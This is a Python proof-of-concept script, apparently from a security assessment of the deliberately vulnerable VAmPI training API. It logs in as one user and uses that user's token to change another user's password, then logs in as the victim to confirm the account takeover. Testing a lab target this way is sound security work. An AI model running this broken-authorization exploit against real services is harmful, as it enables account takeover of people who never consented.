"""Manual proof of concept for F-05: unauthorized password change.

Logs in as name2, then tries to change name1's password using name2's own
token, and confirms the takeover by logging in as name1.

Note: this changes name1's password. Call GET /createdb to reset VAmPI.

Usage:
    python poc/auth_manual.py
"""

import os

import requests

BASE_URL = os.environ.get("VAMPI_URL", "http://localhost:5000").rstrip("/")
TIMEOUT = 10


def main() -> None:
    # 1. Log in as name2 (not name1)
    login = requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": "name2", "password": "pass2"},
        timeout=TIMEOUT,
    )
    headers = {"Authorization": f"Bearer {login.json()['auth_token']}"}

    # 2. Try to change name1's password, using name2's token
    response = requests.put(
        f"{BASE_URL}/users/v1/name1/password",
        json={"password": "hacked123"},
        headers=headers,
        timeout=TIMEOUT,
    )
    print("Status code:", response.status_code)
    print("Response:", response.text or "(empty body)")

    # 3. Confirm by logging in as name1 with the new password
    confirm = requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": "name1", "password": "hacked123"},
        timeout=TIMEOUT,
    )
    print("\nLogin as name1 with new password, status:", confirm.status_code)


if __name__ == "__main__":
    main()
